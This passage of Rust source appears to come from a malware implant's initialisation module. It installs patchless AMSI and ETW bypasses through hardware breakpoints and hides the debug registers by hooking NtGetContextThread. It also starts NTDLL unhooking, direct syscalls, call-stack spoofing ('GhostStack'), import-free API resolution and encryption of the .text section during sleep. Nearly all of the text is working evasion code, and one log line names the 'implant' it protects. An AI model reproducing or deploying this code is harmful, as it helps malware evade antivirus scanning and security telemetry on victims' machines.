        // - Calls GetProcAddress for AmsiScanBuffer
        // - Calls Get/SetThreadContext to set DR0
        // - Calls AddVectoredExceptionHandler to register VEH
        // All standard Win32 operations, no undefined behavior.
        unsafe {
            let result = super::hwbp_install_amsi_bypass();
            match result {
                0 => {
                    log::info!("[HWBP] AMSI bypass installed (DR0 = AmsiScanBuffer)");
                    true
                }
                -1 => {
                    log::info!("[HWBP] amsi.dll not loaded -- no bypass needed");
                    true  // not loaded = already "bypassed"
                }
                -2 => {
                    log::warn!("[HWBP] AmsiScanBuffer not found in amsi.dll");
                    false
                }
                _ => {
                    log::error!("[HWBP] AMSI bypass failed: thread context error ({})", result);
                    false
                }
            }
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn install_amsi() -> bool {
        log::debug!("[HWBP] AMSI not applicable on this platform");
        true
    }

    /// Install patchless ETW bypass via hardware breakpoint on DR1.
    ///
    /// Sets DR1 = address of EtwEventWrite. When EtwEventWrite is called,
    /// VEH intercepts and returns ERROR_SUCCESS (0) -- no events written.
    ///
    /// Returns true on success.
    #[cfg(target_os = "windows")]
    pub fn install_etw() -> bool {
        // SAFETY: Same as install_amsi -- standard Win32 calls only.
        unsafe {
            let result = super::hwbp_install_etw_bypass();
            match result {
                0 => {
                    log::info!("[HWBP] ETW bypass installed (DR1 = EtwEventWrite)");
                    true
                }
                -2 => {
                    log::warn!("[HWBP] EtwEventWrite not found in ntdll");
                    false
                }
                _ => {
                    log::error!("[HWBP] ETW bypass failed: error {}", result);
                    false
                }
            }
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn install_etw() -> bool {
        log::debug!("[HWBP] ETW not applicable on this platform");
        true
    }

    /// Install patchless ETW Extended bypass via hardware breakpoint on DR2.
    ///
    /// Optional -- EtwEventWriteEx may not exist on all Windows versions.
    /// Returns true on success, true if function not found (non-critical).
    #[cfg(target_os = "windows")]
    pub fn install_etw_ex() -> bool {
        // SAFETY: Same pattern as above.
        unsafe {
            let result = super::hwbp_install_etw_ex_bypass();
            match result {
                0 => {
                    log::info!("[HWBP] ETW Ex bypass installed (DR2 = EtwEventWriteEx)");
                    true
                }
                -2 => {
                    log::debug!("[HWBP] EtwEventWriteEx not found (optional, non-critical)");
                    true  // non-critical
                }
                _ => {
                    log::warn!("[HWBP] ETW Ex bypass failed: error {}", result);
                    false
                }
            }
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn install_etw_ex() -> bool { true }

    /// Install all available hardware breakpoint bypasses.
    ///
    /// Installs AMSI (DR0) + ETW (DR1) + ETW Ex (DR2) in sequence.
    /// Returns true if at least AMSI and ETW bypasses succeeded.
    pub fn install_all() -> bool {
        let amsi_ok = install_amsi();
        let etw_ok = install_etw();
        let _etw_ex_ok = install_etw_ex();  // optional

        if amsi_ok && etw_ok {
            log::info!("[HWBP] All patchless bypasses installed");
        }

        amsi_ok && etw_ok
    }

    /// Remove all hardware breakpoints, unregister VEH, and remove DR concealment hook.
    ///
    /// Clears DR0-DR3, removes the vectored exception handler, restores
    /// NtGetContextThread to its original state.
    /// Safe to call multiple times.
    #[cfg(target_os = "windows")]
    pub fn remove_all() {
        // SAFETY: hwbp_remove_all clears debug registers via SetThreadContext,
        // calls RemoveVectoredExceptionHandler, and restores NtGetContextThread.
        // All are safe Win32 calls.
        unsafe {
            super::hwbp_remove_all();
            log::info!("[HWBP] All hardware breakpoints removed, VEH unregistered, DR hook restored");
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn remove_all() {}

    /// Get the current bypass status as a bitmask.
    ///
    /// Returns:
    /// - bit 0 (1): AMSI bypass active (DR0 = AmsiScanBuffer)
    /// - bit 1 (2): ETW bypass active (DR1 = EtwEventWrite)
    /// - bit 2 (4): ETW Ex bypass active (DR2 = EtwEventWriteEx)
    /// - bit 3 (8): DR concealment hook active (NtGetContextThread hooked)
    /// - 0: nothing active
    #[cfg(target_os = "windows")]
    pub fn status() -> u32 {
        // SAFETY: hwbp_get_status reads boolean flags. No side effects.
        unsafe { super::hwbp_get_status() as u32 }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn status() -> u32 { 0 }

    /// Check if any hardware breakpoint bypass is active.
    pub fn is_active() -> bool {
        status() > 0
    }
}

// ============================================================================
// NativeInitReport — Typed record of every subsystem's init status
//
// WHY: init_all() is called BEFORE env_logger::init_from_env() in main().
// Any log::info!/warn!/error! call before the logger is initialized is a
// silent no-op — the message is discarded forever, masking ALL startup errors.
//
// Pattern:
//   1. Use eprintln!() for pre-logger output (always reaches stderr).
//   2. Collect per-subsystem status into NativeInitReport.
//   3. Return report to main() which logs it AFTER the logger starts.
//   4. Each subsystem failure is non-fatal (partial init is acceptable).
// ============================================================================

/// Per-subsystem init status. Non-exhaustive to allow future subsystems.
#[derive(Debug, Clone)]
pub struct NativeInitReport {
    /// NTDLL unhooking via disk or KnownDlls
    pub unhook_ok:      bool,
    /// Number of direct syscalls resolved (>0 means success)
    pub syscall_count:  i32,
    /// GhostStack (call stack spoofing)
    pub ghoststack_ok:  bool,
    /// HWBP patchless AMSI/ETW bypass
    pub hwbp_ok:        bool,
    /// PEB resolver (import-free API resolution)
    pub peb_ok:         bool,
    /// Foliage sleep (.text encryption during sleep)
    pub foliage_ok:     bool,
    /// SSN for NtAllocateVirtualMemory (None = not resolved)
    pub ssn_alloc:      Option<u32>,
    /// SSN for NtProtectVirtualMemory
    pub ssn_protect:    Option<u32>,
}

impl NativeInitReport {
    /// Returns true if the core engine (syscalls + PEB) is operational.
    /// Subsystem failures (ghoststack, hwbp, foliage) are non-fatal.
    pub fn is_core_ok(&self) -> bool {
        self.syscall_count > 0 && self.peb_ok
    }

    /// Log the full report using the currently active logger.
    /// Call this AFTER env_logger::init_from_env() to ensure output is visible.
    pub fn log_summary(&self) {
        if self.unhook_ok {
            log::info!("[Native] NTDLL unhooking:   OK");
        } else {
            log::warn!("[Native] NTDLL unhooking:   FAILED (direct syscalls still work)");
        }
        log::info!("[Native] Direct syscalls:   {} resolved", self.syscall_count);
        if let Some(ssn) = self.ssn_alloc {
            log::info!("[Native]   NtAllocateVirtualMemory SSN: 0x{:X}", ssn);
        }
        if let Some(ssn) = self.ssn_protect {
            log::info!("[Native]   NtProtectVirtualMemory  SSN: 0x{:X}", ssn);
        }
        if self.ghoststack_ok {
            log::info!("[Native] GhostStack:        OK (call stack spoofing active)");
        } else {
            log::warn!("[Native] GhostStack:        FAILED (stack walk may reveal implant)");
        }
        if self.hwbp_ok {
            log::info!("[Native] HWBP bypass:       OK (patchless AMSI/ETW active)");
        } else {
            log::warn!("[Native] HWBP bypass:       PARTIAL (memory patch fallback)");
        }
        if self.peb_ok {
            log::info!("[Native] PEB resolver:      OK (import-free API resolution active)");
        } else {
            log::warn!("[Native] PEB resolver:      FAILED");
        }
        if self.foliage_ok {
            log::info!("[Native] Foliage sleep:     OK (.text encryption during sleep active)");
        } else {
            log::warn!("[Native] Foliage sleep:     FAILED (standard sleep fallback)");
        }
    }
}

/// Initialize all native stealth modules.
///
/// # Important: Pre-Logger Safety
///
/// This function runs **before** `env_logger::init_from_env()`. Any `log::*`
/// macro call here would be silently discarded (no logger registered yet).
/// We use `eprintln!` for immediate stderr output and return a `NativeInitReport`
/// for deferred structured logging once the logger is active.
///
/// # Returns
/// `(bool, NativeInitReport)`:
///   - `bool` — true if the core engine is operational (for backwards compat)
///   - `NativeInitReport` — full per-subsystem status for post-logger logging
pub fn init_all() -> (bool, NativeInitReport) {
    // Use eprintln! — always goes to stderr, works before logger init
    eprintln!("[Native] Initializing stealth engine (pre-logger)...");

    let unhook_ok = init();

    let mut report = NativeInitReport {
        unhook_ok,
        syscall_count:  0,
        ghoststack_ok:  false,
        hwbp_ok:        false,
        peb_ok:         false,
        foliage_ok:     false,
        ssn_alloc:      None,
        ssn_protect:    None,
    };

    #[cfg(target_os = "windows")]
    {
        // --- Direct syscall resolution ---
        report.syscall_count = direct_syscall::init();
        eprintln!("[Native] Direct syscalls: {} resolved", report.syscall_count);

        report.ssn_alloc    = direct_syscall::get_syscall_number("NtAllocateVirtualMemory");
        report.ssn_protect  = direct_syscall::get_syscall_number("NtProtectVirtualMemory");

        // --- GhostStack: call stack spoofing ---
        report.ghoststack_ok = ghoststack::init();
        if !report.ghoststack_ok {
            eprintln!("[Native] WARN: GhostStack init failed");
        }

        // --- HWBP: patchless AMSI/ETW bypass ---
        report.hwbp_ok = hwbp_bypass::install_all();
        if !report.hwbp_ok {
            eprintln!("[Native] WARN: HWBP bypass partially failed");
        }

        // --- PEB resolver: import-free API resolution ---
        report.peb_ok = peb_resolver::init();
        if !report.peb_ok {
            eprintln!("[Native] WARN: PEB resolver init failed");
        }

        // --- Foliage sleep: .text section encryption during sleep ---
        report.foliage_ok = foliage::init();
        if !report.foliage_ok {
            eprintln!("[Native] WARN: Foliage sleep init failed");
        }
    }

    let core_ok = report.is_core_ok();
    eprintln!(
        "[Native] Engine ready: core={} unhook={} syscalls={}",
        core_ok, report.unhook_ok, report.syscall_count
    );

    (core_ok || report.unhook_ok, report)
}
